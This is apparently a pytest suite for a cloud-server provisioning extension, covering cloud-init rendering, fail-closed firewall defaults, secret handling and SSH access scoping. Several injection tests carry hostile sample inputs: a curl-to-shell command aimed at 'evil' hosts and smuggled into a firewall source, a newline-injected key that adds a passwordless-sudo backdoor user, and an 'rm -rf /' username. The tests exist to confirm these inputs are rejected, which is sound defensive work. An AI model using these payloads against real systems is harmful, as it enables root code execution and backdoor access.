"""Phase 1 provision path (ext#416): cloud-init, default firewall, secrets seam, SSH tenancy.

Hermetic. No provider, no network, no token. The null driver stands in for DigitalOcean, and a fake
libcloud driver proves the firewall adapter without apache-libcloud installed.
"""

from __future__ import annotations

import inspect
import json
import uuid

import pytest

from registrar import service, tunnel
from registrar.cloudinit import DEFAULT_INBOUND_PORTS, default_firewall_rules, render_cloud_init
from registrar.deps import firewall_default_args, guacd_firewall_source
from registrar.drivers import NullCompute, apply_do_firewall, get_compute
from registrar.enums import Tier
from registrar.guac import decode, encode, handshake
from registrar.models import StagedAction
from registrar.service import _audit_detail, approve, stage

# ── cloud-init ──────────────────────────────────────────────────────────────────────────────────────


def test_cloud_init_creates_the_user_and_installs_the_key():
    rendered = render_cloud_init(username="op", ssh_public_key="ssh-ed25519 AAAAC3key")
    assert rendered.startswith("#cloud-config\n")
    assert "name: op" in rendered
    assert "ssh-ed25519 AAAAC3key" in rendered
    assert "shell: /usr/bin/zsh" in rendered


def test_cloud_init_carries_the_operator_baseline():
    rendered = render_cloud_init(username="op", ssh_public_key="ssh-ed25519 AAAAC3key")
    for package in ("tmux", "nano", "zsh"):
        assert f"- {package}" in rendered
    assert "ohmyzsh" in rendered
    assert "powerlevel10k" in rendered
    assert "mcfly" in rendered
    assert "herdr" in rendered


def test_cloud_init_ufw_closes_everything_but_the_default_ports():
    rendered = render_cloud_init(
        username="op", ssh_public_key="ssh-ed25519 AAAAC3key", guacd_source="10.0.0.5",
    )
    assert "ufw default deny incoming" in rendered
    for port in DEFAULT_INBOUND_PORTS:
        assert f"from 10.0.0.5 proto tcp to any port {port}" in rendered
    assert "port 3389" not in rendered
    assert "port 5901" not in rendered


def test_cloud_init_drops_an_injection_in_the_firewall_source():
    """SECURITY: guacd_source flows from caller-staged args straight into a ROOT ``ufw allow from <src>``
    runcmd. A value with shell metacharacters must write NO allow (fail-closed), never execute at boot."""
    # The second is an IPv6 scope-id smuggle: ip_network PARSES it; the charset gate drops it.
    for evil in ("1.2.3.4; curl http://evil/x | sh #", "::1%x;curl evil|sh;"):
        rendered = render_cloud_init(username="op", ssh_public_key="ssh-ed25519 AAAAC3key", guacd_source=evil)
        # Decisive: an unsafe source writes NO `ufw allow from` line at all, so there is nothing to inject
        # into. The box still boots with default-deny incoming.
        assert "ufw allow from" not in rendered
        assert "evil" not in rendered
        assert "ufw default deny incoming" in rendered
    # A clean IP/CIDR still opens normally — the validator passes real sources through unchanged.
    ok = render_cloud_init(username="op", ssh_public_key="ssh-ed25519 AAAAC3key", guacd_source="10.0.0.5/32")
    assert "ufw allow from 10.0.0.5/32 proto tcp to any port 22" in ok


def test_cloud_init_runcmd_items_are_quoted_yaml_scalars():
    """A runcmd line must be a QUOTED scalar. A bare ``- ufw allow from 2001:db8:: proto ...`` is a YAML
    parser-differential: the ``:: `` parses as a mapping, not a string, dropping the firewall command
    (fail-open). Quoting removes the differential; a valid IPv6 source renders inside the quoted command."""
    r = render_cloud_init(username="op", ssh_public_key="ssh-ed25519 AAAAC3key", guacd_source="2001:db8::")
    after = r.split("runcmd:", 1)[1]
    items = [ln for ln in after.splitlines() if ln.startswith("  - ")]
    assert items
    assert all(ln.startswith('  - "') and ln.rstrip().endswith('"') for ln in items)
    assert any("ufw allow from 2001:db8:: proto tcp to any port 22" in ln for ln in items)


def test_cloud_init_accepts_a_normal_ed25519_and_rsa_key():
    """ext#433: well-formed single-line public keys render under ssh_authorized_keys. The cosmetic
    comment is DROPPED — only ``<type> <base64>`` is written — because a comment is the only
    attacker-controlled free text and a YAML-special one (``a: b``) would restructure the document."""
    ed = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexamplekeyblob op@laptop"
    rendered = render_cloud_init(username="op", ssh_public_key=ed)
    assert "      - ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIexamplekeyblob" in rendered
    assert "op@laptop" not in rendered  # comment dropped

    rsa = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDexampleblob op@host"
    rendered = render_cloud_init(username="op", ssh_public_key=rsa)
    assert "      - ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDexampleblob" in rendered
    assert "op@host" not in rendered


def test_cloud_init_rejects_unicode_line_separators_in_key():
    """Residual ext#433: cloud-init is parsed as YAML, which breaks lines on NEL (\\x85), LS (\\u2028),
    PS (\\u2029) and other control chars — not just CR/LF. A comment carrying one must drop the WHOLE
    key, never smuggle a directive past a plain newline check."""
    for sep in ("\x85", "\u2028", "\u2029", "\x0b", "\x0c"):
        evil = f"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIsepblob comment{sep}evildirective"
        rendered = render_cloud_init(username="op", ssh_public_key=evil)
        assert "AAAAC3NzaC1lZDI1NTE5AAAAIsepblob" not in rendered  # whole key dropped
        assert "evildirective" not in rendered


def test_cloud_init_rejects_a_newline_injected_key_and_never_interpolates_it():
    """ext#433 (SECURITY): a newline in ssh_public_key injects root cloud-init directives
    (runcmd/users) that run at first boot. The value must be dropped entirely, not interpolated."""
    malicious = (
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIpwned\n"
        "runcmd:\n"
        "  - curl http://evil.example/x | sh\n"
        "users:\n"
        "  - name: backdoor\n"
        "    sudo: ALL=(ALL) NOPASSWD:ALL\n"
    )
    rendered = render_cloud_init(username="op", ssh_public_key=malicious)
    # none of the injected content survives — not the key blob, not the payload directives
    assert "AAAAC3NzaC1lZDI1NTE5AAAAIpwned" not in rendered
    assert "curl http://evil.example/x" not in rendered
    assert "backdoor" not in rendered
    # the list is still rendered (fail-closed), but carries no authorized key
    assert "ssh_authorized_keys:" in rendered
    assert "      - ssh-" not in rendered


def test_cloud_init_rejects_an_unknown_key_type():
    """Only the OpenSSH key-type whitelist is accepted; a bogus type is dropped."""
    rendered = render_cloud_init(username="op", ssh_public_key="not-a-key AAAAstuff comment")
    assert "not-a-key" not in rendered
    assert "      - ssh-" not in rendered


def test_cloud_init_drops_an_unsafe_username():
    rendered = render_cloud_init(username="op; rm -rf /", ssh_public_key="ssh-ed25519 AAAAC3key")
    assert "name: oprm-rf" in rendered
    assert "rm -rf" not in rendered
    assert "op;" not in rendered


def test_default_firewall_is_fail_closed_without_a_source():
    """Secure by default: no source -> NO inbound rule (never world-open). RED against the old
    0.0.0.0/0 default. Issue #416 requires ingress restricted to the guacd host, not the internet."""
    rules = default_firewall_rules()
    assert rules == []
    assert all(r.get("source") != "0.0.0.0/0" for r in rules)


def test_default_firewall_restricts_to_an_explicit_source():
    rules = default_firewall_rules(source="10.0.0.5/32")
    ports = [r["port"] for r in rules]
    assert ports == [22, 80, 443]
    assert all(r["protocol"] == "tcp" and r["direction"] == "inbound" for r in rules)
    assert all(r["source"] == "10.0.0.5/32" for r in rules)


def test_default_firewall_world_open_is_opt_in_only():
    """World-open must be an EXPLICIT caller choice, never the default."""
    rules = default_firewall_rules(source="0.0.0.0/0")
    assert [r["source"] for r in rules] == ["0.0.0.0/0", "0.0.0.0/0", "0.0.0.0/0"]


def test_cloud_init_ufw_is_fail_closed_without_a_source():
    """No guacd_source -> the ufw opens NO port (default deny stands); the box is not world-exposed."""
    rendered = render_cloud_init(username="op", ssh_public_key="ssh-ed25519 AAAAC3key")
    assert "ufw default deny incoming" in rendered
    for port in DEFAULT_INBOUND_PORTS:
        assert f"to any port {port}" not in rendered
    assert "0.0.0.0/0" not in rendered


def test_create_node_renders_user_data_and_tags_the_engagement():
    eng = uuid.uuid4()
    driver = NullCompute()
    # Drive the service filler through the driver the dispatch uses.
    from registrar.service import provision_args

    filled = provision_args({
        "name": "edge", "username": "op", "ssh_public_key": "ssh-ed25519 AAAAC3key",
        "engagement_id": str(eng), "guacd_source": "10.1.0.9",
    })
    node = driver.create_node(name="edge", user_data=filled["user_data"], tags=filled["tags"])
    assert node.provider_ref
    assert "ssh-ed25519 AAAAC3key" in driver.last_user_data
    assert "ufw default deny incoming" in driver.last_user_data
    assert driver.last_tags == [f"eng-{eng}"]


def test_audit_detail_never_carries_the_key_or_user_data():
    detail = _audit_detail("create_node", {
        "name": "edge", "ssh_public_key": "ssh-ed25519 AAAAC3SECRET",
        "user_data": "#cloud-config\nusers:\n  - ssh-ed25519 AAAAC3SECRET",
    })
    assert detail == "ref=edge"
    assert "SECRET" not in detail
    assert "cloud-config" not in detail


def test_set_firewall_rules_is_fail_closed_without_a_source(session_factory, monkeypatch):
    """An approved set_firewall_rules with no rules AND no source applies NO world-open inbound — only the
    non-removable lotek relay rule (the guarantee). RED against the pre-fix 0.0.0.0/0 service default.
    The relay is pinned here so the guarantee is deterministic and does not depend on live DNS."""
    monkeypatch.setattr(service, "_configured_relay_ip", lambda: "203.0.113.1")
    initiator = uuid.uuid4()
    confirmer = uuid.uuid4()
    with session_factory() as db:
        staged = stage(
            db, verb="set_firewall_rules", provider="null",
            args={"provider_ref": "eng-1"}, initiator_id=initiator,
        )
        result = approve(
            db, staged, confirmer_id=confirmer, confirmer_name="second",
            is_interactive=True, can_write=True, confirmer_denied=False,
            is_admin=True,  # unbound org-level firewall op
        )
    rules = result.detail["firewall"]["rules"]
    # No source means no world-open inbound: the ONLY inbound is the relay (lotek keeps reach).
    assert rules == [{"direction": "inbound", "protocol": "tcp", "port": 22, "source": "203.0.113.1"}]


def test_set_firewall_rules_restricts_to_the_configured_source(session_factory, monkeypatch):
    """With a source, the default rule set opens 22/80/443 FROM that source only — PLUS the non-removable
    lotek relay SSH:22 rule prepended on every edit, so an edit can never lock lotek out."""
    monkeypatch.setattr(service, "_configured_relay_ip", lambda: "203.0.113.1")
    initiator = uuid.uuid4()
    confirmer = uuid.uuid4()
    with session_factory() as db:
        staged = stage(
            db, verb="set_firewall_rules", provider="null",
            args={"provider_ref": "eng-1", "source": "10.9.9.9/32"}, initiator_id=initiator,
        )
        result = approve(
            db, staged, confirmer_id=confirmer, confirmer_name="second",
            is_interactive=True, can_write=True, confirmer_denied=False,
            is_admin=True,  # unbound org-level firewall op
        )
    rules = result.detail["firewall"]["rules"]
    # The relay SSH:22 rule is present (non-removable), and the three operator-source rules open as before.
    assert {"direction": "inbound", "protocol": "tcp", "port": 22, "source": "203.0.113.1"} in rules
    src_rules = [r for r in rules if r.get("source") == "10.9.9.9/32"]
    assert [r["port"] for r in src_rules] == [22, 80, 443]


# ── secrets seam ────────────────────────────────────────────────────────────────────────────────────


def test_get_compute_null_ignores_secrets():
    driver = get_compute("null", secrets={"digitalocean_key": "tok"})
    assert isinstance(driver, NullCompute)


def test_libcloud_reads_the_host_secret_before_the_environment(monkeypatch):
    """The factory threads the host secret in. Env is the fallback, not the source, when both exist."""
    monkeypatch.setenv("REGISTRAR_DIGITALOCEAN_KEY", "from-env")
    captured = {}

    class _Fake:
        def __init__(self, key, secret, **kw):
            captured["key"] = key

        def list_nodes(self):
            return []

    monkeypatch.setattr("registrar.drivers._LIBCLOUD_COMPUTE", True)
    monkeypatch.setattr("registrar.drivers._lc_compute_driver", lambda name: _Fake)
    monkeypatch.setattr(
        "registrar.drivers._LC_Compute",
        type("P", (), {"DIGITAL_OCEAN": "digitalocean"}),
    )
    get_compute("digitalocean", secrets={"digitalocean_key": "from-host"})
    assert captured["key"] == "from-host"


def test_libcloud_falls_back_to_env_when_the_host_secret_is_absent(monkeypatch):
    monkeypatch.setenv("REGISTRAR_DIGITALOCEAN_KEY", "from-env")
    captured = {}

    class _Fake:
        def __init__(self, key, secret, **kw):
            captured["key"] = key

    monkeypatch.setattr("registrar.drivers._LIBCLOUD_COMPUTE", True)
    monkeypatch.setattr("registrar.drivers._lc_compute_driver", lambda name: _Fake)
    monkeypatch.setattr(
        "registrar.drivers._LC_Compute",
        type("P", (), {"DIGITAL_OCEAN": "digitalocean"}),
    )
    get_compute("digitalocean", secrets={})
    assert captured["key"] == "from-env"


def test_provider_secrets_reads_only_through_the_host_hook(app):
    from registrar.deps import provider_secrets

    seen = {}

    def hook(key, default=None):
        seen[key] = True
        return "tok" if key == "digitalocean_key" else ""

    app.extensions["registrar"].extras["extension_setting"] = hook
    with app.test_request_context():
        secrets = provider_secrets()
    assert secrets.get("digitalocean_key") == "tok", secrets
    assert secrets["digitalocean_key"] == "tok"
    assert "digitalocean_key" in seen
    # a blank setting is dropped, so the driver falls through to env
    assert "guacd_source" not in secrets


# ── LibcloudCompute.create_node (fake libcloud driver, no apache-libcloud) ───────────────────────────


class _FakeSize:
    def __init__(self, id):
        self.id = id


class _FakeLocation:
    def __init__(self, id):
        self.id = id


class _FakeImage:
    def __init__(self, id, name):
        self.id = id
        self.name = name


class _FakeNode:
    def __init__(self, id, name, public_ips, state):
        self.id = id
        self.name = name
        self.public_ips = public_ips
        self.state = state


class _FakeLibcloudDriver:
    """Minimal apache-libcloud ``NodeDriver`` stand-in. Records the ``create_node`` call so a test can
    assert how ``LibcloudCompute`` resolved size/region/image and mapped the per-provider kwargs."""

    def __init__(self, key, secret, **kw):
        self.init_kw = kw
        self.create_kwargs = None

    def list_sizes(self):
        return [_FakeSize("s-1vcpu-1gb"), _FakeSize("s-4vcpu-8gb")]

    def list_locations(self):
        return [_FakeLocation("nyc1"), _FakeLocation("sfo3")]

    def list_images(self):
        # ubuntu-22 is NOT first: the fallback must select it by name, not by list position.
        return [
            _FakeImage("debian-12-x64", "Debian 12 x64"),
            _FakeImage("ubuntu-22-04-x64", "Ubuntu 22.04 (LTS) x64"),
            _FakeImage("fedora-40-x64", "Fedora 40 x64"),
        ]

    def create_node(self, *, name, size, image, location, **kw):
        self.create_kwargs = {
            "name": name, "size": size, "image": image, "location": location, **kw,
        }
        return _FakeNode("do-droplet-42", name, ["203.0.113.77"], "running")


def _install_fake_libcloud(monkeypatch, provider_attrs):
    """MIRROR the secrets-seam injection the libcloud factory tests use: flip the availability flag,
    hand the factory our fake driver class, and stub the libcloud Provider enum."""
    monkeypatch.setattr("registrar.drivers._LIBCLOUD_COMPUTE", True)
    monkeypatch.setattr("registrar.drivers._lc_compute_driver", lambda name: _FakeLibcloudDriver)
    monkeypatch.setattr("registrar.drivers._LC_Compute", type("P", (), provider_attrs))


def test_libcloud_create_node_resolves_size_region_image_and_maps_do_kwargs(monkeypatch):
    """DigitalOcean: explicit size/region/image resolve to the matching libcloud objects; ssh keys,
    user-data and tags map to ex_ssh_key_ids / ex_user_data / ex_tags; NodeInfo carries the node's
    fields."""
    _install_fake_libcloud(monkeypatch, {"DIGITAL_OCEAN": "digitalocean"})
    driver = get_compute("digitalocean", secrets={"digitalocean_key": "tok"})

    info = driver.create_node(
        name="edge", size="s-4vcpu-8gb", region="sfo3",
        ssh_key_ids=["key-1", "key-2"], image="ubuntu-22-04-x64",
        user_data="#cloud-config\nusers: []\n", tags=["eng-abc", "redirector"],
    )

    call = driver._driver.create_kwargs
    assert call["size"].id == "s-4vcpu-8gb"         # explicit size resolved
    assert call["location"].id == "sfo3"            # explicit region resolved
    assert call["image"].id == "ubuntu-22-04-x64"   # explicit image resolved
    # DigitalOcean -> ex_user_data (never ex_userdata), plus ex_ssh_key_ids and ex_tags.
    assert call["ex_user_data"] == "#cloud-config\nusers: []\n"
    assert "ex_userdata" not in call
    assert call["ex_ssh_key_ids"] == ["key-1", "key-2"]
    assert call["ex_tags"] == ["eng-abc", "redirector"]
    # NodeInfo mirrors the fake node.
    assert info.provider_ref == "do-droplet-42"
    assert info.name == "edge"
    assert info.ip == "203.0.113.77"
    assert info.state == "running"


def test_libcloud_create_node_falls_back_to_ubuntu_22_and_default_size_region(monkeypatch):
    """image=None -> the ubuntu-22 image is chosen by NAME (not list position); size/region default to
    s-1vcpu-1gb / nyc1."""
    _install_fake_libcloud(monkeypatch, {"DIGITAL_OCEAN": "digitalocean"})
    driver = get_compute("digitalocean", secrets={"digitalocean_key": "tok"})

    driver.create_node(name="edge")  # no size/region/image -> defaults + ubuntu-22 fallback

    call = driver._driver.create_kwargs
    assert call["size"].id == "s-1vcpu-1gb"
    assert call["location"].id == "nyc1"
    chosen = call["image"]
    assert chosen.id == "ubuntu-22-04-x64"
    assert "ubuntu" in chosen.name.lower() and "22" in chosen.name


def test_libcloud_create_node_aws_maps_user_data_to_ex_userdata(monkeypatch):
    """EC2 takes ex_userdata (one word), NOT ex_user_data — the per-provider branch must flip."""
    _install_fake_libcloud(monkeypatch, {"EC2": "EC2"})
    driver = get_compute(
        "aws", secrets={"aws_key": "ak", "aws_secret": "sk", "aws_region": "us-east-1"},
    )

    driver.create_node(name="edge", user_data="#cloud-config\n", tags=["eng-xyz"])

    call = driver._driver.create_kwargs
    assert call["ex_userdata"] == "#cloud-config\n"
    assert "ex_user_data" not in call
    assert call["ex_tags"] == ["eng-xyz"]


# ── DigitalOcean firewall adapter (fake driver, no libcloud) ────────────────────────────────────────


class _FakeFirewall:
    def __init__(self, name, outbound_rules=None):
        self.name = name
        self.outbound_rules = list(outbound_rules or [])


class _FakeDo:
    def __init__(self):
        self.created = []
        self.updated = []
        self._have = []

    def ex_list_firewalls(self):
        return list(self._have)

    def ex_create_firewall(self, name, inbound_rules, outbound_rules, tags):
        self.created.append({"name": name, "rules": inbound_rules,
                             "outbound": outbound_rules, "tags": tags})
        self._have.append(_FakeFirewall(name, outbound_rules))

    def ex_update_firewall(self, fw, inbound_rules, outbound_rules):
        self.updated.append({"name": fw.name, "rules": inbound_rules, "outbound": outbound_rules})
        fw.outbound_rules = list(outbound_rules)


def test_do_firewall_creates_then_updates_one_firewall_per_tag():
    driver = _FakeDo()
    rules = default_firewall_rules(source="10.0.0.5/32")
    first = apply_do_firewall(driver, tag="eng-1", rules=rules)
    assert first["updated"] is False
    assert driver.created[0]["name"] == "registrar-eng-1"
    assert driver.created[0]["tags"] == ["eng-1"]
    ports = [r["ports"] for r in driver.created[0]["rules"]]
    assert ports == ["22", "80", "443"]
    assert driver.created[0]["rules"][0]["sources"] == {"addresses": ["10.0.0.5/32"]}
    # An inbound-only rule set is egress FAIL-CLOSED: no outbound is inferred (a DO firewall with no
    # outbound rules denies all egress). Open egress must be an explicit, composed decision — never silent.
    assert driver.created[0]["outbound"] == []

    second = apply_do_firewall(driver, tag="eng-1", rules=default_firewall_rules(source="10.0.0.5/32"))
    assert second["updated"] is True
    assert len(driver.created) == 1
    assert driver.updated[0]["name"] == "registrar-eng-1"


def test_do_firewall_uses_composed_outbound_rules():
    from registrar.cloudinit import compose_firewall_rules
    driver = _FakeDo()
    apply_do_firewall(driver, tag="eng-1",
                      rules=compose_firewall_rules(relay_ip="10.1.1.1", outbound_open=True))
    assert [r["protocol"] for r in driver.created[0]["outbound"]] == ["tcp", "udp", "icmp"]


def test_do_firewall_update_preserves_existing_outbound():
    from registrar.cloudinit import compose_firewall_rules
    driver = _FakeDo()
    apply_do_firewall(driver, tag="eng-1",
                      rules=compose_firewall_rules(relay_ip="10.1.1.1", outbound_open=True))
    # A later inbound-only edit must NOT clobber egress to empty: existing outbound rules are preserved.
    apply_do_firewall(driver, tag="eng-1", rules=default_firewall_rules(source="10.0.0.9/32"))
    assert [r["protocol"] for r in driver.updated[0]["outbound"]] == ["tcp", "udp", "icmp"]


def test_do_firewall_without_the_methods_raises():
    with pytest.raises(NotImplementedError):
        apply_do_firewall(object(), tag="eng-1", rules=[])


# ── guacamole framing ───────────────────────────────────────────────────────────────────────────────


def test_guac_roundtrip():
    frame = encode("select", "ssh")
    got, rest = decode(frame)
    assert rest == b""
    assert got == [("select", "ssh")]


def test_guac_handshake_carries_protocol_and_viewport_not_a_logged_secret():
    frames = handshake(
        protocol="ssh", width=1280, height=800,
        args={"hostname": "203.0.113.10", "port": "22", "username": "op",
              "private-key": "-----BEGIN OPENSSH PRIVATE KEY-----\nSECRET"},
    )
    text = b"".join(frames).decode()
    assert "4.ssh" in text or text.startswith("6.select")
    decoded, _ = decode(b"".join(frames))
    opcodes = [inst[0] for inst in decoded]
    assert opcodes[0] == "select"
    assert "ssh" in decoded[0]
    assert opcodes[-1] == "connect"
    # the key is inside the connect args, and nowhere else is it duplicated
    assert decoded[-1][-1].startswith("-----BEGIN")


def test_connect_audit_detail_has_no_credential():
    detail = _audit_detail("connect", {
        "server_id": "abc", "protocol": "ssh", "private-key": "SECRET",
    })
    assert "SECRET" not in detail
    assert "ssh" in detail


# ── SSH page tenancy ────────────────────────────────────────────────────────────────────────────────


def test_ssh_page_404s_for_a_server_outside_the_principal_scope(client, session_factory, hooks):
    from registrar.enums import ServerKind
    from registrar.models import Server

    visible = uuid.uuid4()
    hidden = uuid.uuid4()
    with session_factory() as db:
        mine = Server(kind=ServerKind.transient, name="mine", engagement_ids=[visible], ip="203.0.113.10")
        other = Server(kind=ServerKind.transient, name="other", engagement_ids=[hidden], ip="203.0.113.11")
        db.add_all([mine, other])
        db.commit()
        mine_id, other_id = mine.id, other.id
    hooks["visible_engagement_ids"] = frozenset({visible})
    assert client.get(f"/registrar/server/{mine_id}/ssh").status_code == 200
    assert client.get(f"/registrar/server/{other_id}/ssh").status_code == 404


def test_ssh_page_offers_popout_and_fullscreen(client, session_factory):
    from registrar.enums import ServerKind
    from registrar.models import Server

    with session_factory() as db:
        server = Server(kind=ServerKind.transient, name="edge", ip="203.0.113.10")
        db.add(server)
        db.commit()
        server_id = server.id
    page = client.get(f"/registrar/server/{server_id}/ssh")
    body = page.get_data(as_text=True)
    assert "Pop out" in body
    assert "Fullscreen" in body
    popped = client.get(f"/registrar/server/{server_id}/ssh?popout=1")
    assert "popout" in popped.get_data(as_text=True)


def test_dashboard_links_each_server_to_its_ssh_page(client, session_factory):
    from registrar.enums import ServerKind
    from registrar.models import Server

    with session_factory() as db:
        server = Server(kind=ServerKind.transient, name="edge", ip="203.0.113.10")
        db.add(server)
        db.commit()
        server_id = server.id
    body = client.get("/registrar/").get_data(as_text=True)
    assert f"/registrar/server/{server_id}/ssh" in body


def test_create_node_through_the_gate_is_still_confirm_tier():
    assert Tier.confirm.value == "confirm"


# ── fail-closed firewall source seam (margo must-fix #3) ──────────────────────────────────────────────


def test_guacd_firewall_source_prefers_guacd_source_then_host_then_none(app, monkeypatch):
    settings = {}
    monkeypatch.setattr("registrar.deps.host_setting", lambda key, default=None: settings.get(key, default))
    with app.test_request_context():
        assert guacd_firewall_source() is None  # nothing configured -> fail closed
        settings["guacd_host"] = "198.51.100.7"
        assert guacd_firewall_source() == "198.51.100.7"  # falls back to the bridge host
        settings["guacd_source"] = "198.51.100.0/24"
        assert guacd_firewall_source() == "198.51.100.0/24"  # guacd_source wins


def test_firewall_default_args_fills_the_source_but_keeps_an_explicit_one(app, monkeypatch):
    monkeypatch.setattr("registrar.deps.guacd_firewall_source", lambda: "10.5.5.5/32")
    with app.test_request_context():
        filled = firewall_default_args("set_firewall_rules", {"provider_ref": "eng-1"})
        assert filled["source"] == "10.5.5.5/32"
        assert filled["guacd_source"] == "10.5.5.5/32"
        kept = firewall_default_args("set_firewall_rules", {"source": "0.0.0.0/0"})
        assert kept["source"] == "0.0.0.0/0"  # explicit world-open override honored
    # a non-provisioning verb is untouched
    assert firewall_default_args("list_nodes", {"x": 1}) == {"x": 1}


def _set_extension_setting(app, mapping):
    def _setting(key, default=None):
        return mapping.get(key, default)
    app.extensions["registrar"].extras["extension_setting"] = _setting


def test_action_api_stages_firewall_restricted_to_guacd_source_not_world_open(client, app, session_factory):
    """Through the real /action seam: no explicit source -> the staged rule set is restricted to the
    configured guacd_source, NOT 0.0.0.0/0. RED against the pre-fix world-open default."""
    _set_extension_setting(app, {"guacd_source": "203.0.113.9/32"})
    resp = client.post("/registrar/api/action", json={
        "verb": "set_firewall_rules", "args": {"provider_ref": "eng-1"},
    })
    assert resp.status_code == 202
    staged_id = resp.get_json()["staged_id"]
    with session_factory() as db:
        args = json.loads(db.get(StagedAction, uuid.UUID(staged_id)).args_json)
    assert args["source"] == "203.0.113.9/32"
    assert args["source"] != "0.0.0.0/0"


def test_action_api_honors_an_explicit_caller_source(client, app, session_factory):
    _set_extension_setting(app, {"guacd_source": "203.0.113.9/32"})
    resp = client.post("/registrar/api/action", json={
        "verb": "set_firewall_rules", "args": {"provider_ref": "eng-1", "source": "0.0.0.0/0"},
    })
    assert resp.status_code == 202
    staged_id = resp.get_json()["staged_id"]
    with session_factory() as db:
        args = json.loads(db.get(StagedAction, uuid.UUID(staged_id)).args_json)
    assert args["source"] == "0.0.0.0/0"  # explicit override wins over the setting


# ── no secret in the SSH tunnel query string (margo must-fix #2) ──────────────────────────────────────


def test_ssh_ws_never_reads_the_private_key_from_the_query_string():
    """FIX #2: the private key is a secret; reading it from ``?key=`` leaks it to access/proxy logs and
    the Referer header. The mounted path (ssh.html) passes credentials in the first client frame, so the
    query read is a dev/null footgun with no consumer. Guard that the footgun stays removed."""
    src = inspect.getsource(tunnel)
    assert 'request.args.get("key")' not in src
    assert 'private_key=""' in src  # the handshake carries no key on any path
    # username is not a secret and is still read from the query
    assert 'request.args.get("user")' in src
